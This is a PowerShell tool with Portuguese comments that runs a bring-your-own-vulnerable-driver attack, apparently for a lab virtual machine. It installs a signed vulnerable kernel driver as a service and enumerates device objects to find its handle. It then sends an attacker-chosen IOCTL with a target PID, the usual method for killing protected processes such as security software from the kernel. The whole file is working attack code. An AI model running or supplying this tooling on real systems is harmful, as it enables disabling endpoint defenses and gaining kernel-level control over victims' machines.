# language: PowerShell, file: tools/byovd.ps1
# BYOVD na bancada: instala um driver assinado vulneravel, abre o device e manda
# o IOCTL. Roda DENTRO da VM (2p-lab) — driver errado da BSOD, e e por isso que
# existe bancada.
#
#   .\byovd.ps1 -Driver C:\lab\driver.sys -Service MeuDrv -KillPid 1234
#   .\byovd.ps1 -Driver C:\lab\driver.sys -Service MeuDrv -Probe
#
# Sem -Ioctl o script so instala, sobe, abre o device e testa o handle: serve
# para descobrir o nome do device e os codigos aceitos antes de arriscar.

param(
    [Parameter(Mandatory = $true)][string]$Driver,
    [string]$Service = 'LabDrv',
    [string]$Device,
    [int]$Ioctl = 0,
    [int]$KillPid = 0,
    [switch]$Probe,
    [switch]$Remove
)

$ErrorActionPreference = 'Stop'

if (-not (Test-Path $Driver)) { throw "driver nao encontrado: $Driver" }
$Driver = (Resolve-Path $Driver).Path

if ($Remove) {
    & sc.exe stop $Service 2>$null | Out-Null
    & sc.exe delete $Service 2>$null | Out-Null
    Write-Host "servico $Service removido"
    exit 0
}

# 1) instala e sobe
Write-Host "instalando $Service -> $Driver"
& sc.exe create $Service type= kernel start= demand binPath= $Driver 2>&1 | Out-Null
& sc.exe start $Service 2>&1 | Select-Object -First 2
Start-Sleep -Seconds 2
$state = (& sc.exe query $Service 2>&1) -join ' '
if ($state -notmatch 'RUNNING') {
    Write-Host "nao subiu. estado: $($state.Trim())" -ForegroundColor Red
    Write-Host "causas comuns: driver nao assinado, CVE diferente, build do Windows incompativel"
    exit 1
}
Write-Host "servico em execucao" -ForegroundColor Green

if ($Probe) {
    # descobre device objects do driver sem IOCTL nenhum
    $objects = Get-ChildItem '\\.\GLOBALROOT\Device' -ErrorAction SilentlyContinue |
        Select-Object -ExpandProperty Name
    Write-Host "devices no sistema (procure o do driver):"
    $objects | Where-Object { $_ -match 'Drv|Lab|Rgb|Ctrl|Km|WinRing|Phy|Asr|Iqv' } |
        ForEach-Object { Write-Host "  $_" }
    $sym = Get-ChildItem '\\.\GLOBALROOT\GLOBAL??' -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -match 'Drv|Lab|Rgb|Ctrl' }
    $sym | ForEach-Object { Write-Host "  link: $($_.Name)" }
    exit 0
}

if (-not $Device) {
    Write-Host "informe -Device \\.\NomeDoDevice (rode com -Probe para descobrir)" -ForegroundColor Yellow
    exit 2
}

# 2) abre o device
Add-Type -Namespace Win32 -Name Kernel -MemberDefinition @'
[DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
public static extern IntPtr CreateFileW(string name, uint access, uint share,
    IntPtr security, uint disposition, uint flags, IntPtr template);
[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool DeviceIoControl(IntPtr handle, uint code, byte[] inbuf,
    uint insize, byte[] outbuf, uint outsize, ref uint returned, IntPtr overlapped);
[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool CloseHandle(IntPtr handle);
'@
$handle = [Win32.Kernel]::CreateFileW($Device, 0xC0000000, 3, [IntPtr]::Zero, 3, 0, [IntPtr]::Zero)
if ($handle -eq [IntPtr]::new(-1)) {
    $code = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Host "CreateFile falhou ($Device) erro $code" -ForegroundColor Red
    exit 3
}
Write-Host "device aberto: $Device" -ForegroundColor Green

if ($KillPid -gt 0 -and $Ioctl -gt 0) {
    # entrada tipica: [pid u32][0][0][0]
    $buffer = [BitConverter]::GetBytes([uint32]$KillPid) + [BitConverter]::GetBytes([uint32]0)
    $returned = [uint32]0
    $ok = [Win32.Kernel]::DeviceIoControl($handle, [uint32]$Ioctl, $buffer, [uint32]$buffer.Length,
        $null, 0, [ref]$returned, [IntPtr]::Zero)
    if ($ok) { Write-Host "IOCTL 0x$($Ioctl.ToString('X')) enviado para PID $KillPid" -ForegroundColor Green }
    else { Write-Host "IOCTL falhou, erro $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red }
}

[Win32.Kernel]::CloseHandle($handle) | Out-Null
Write-Host "driver $Service continua carregado; remova com -Remove"
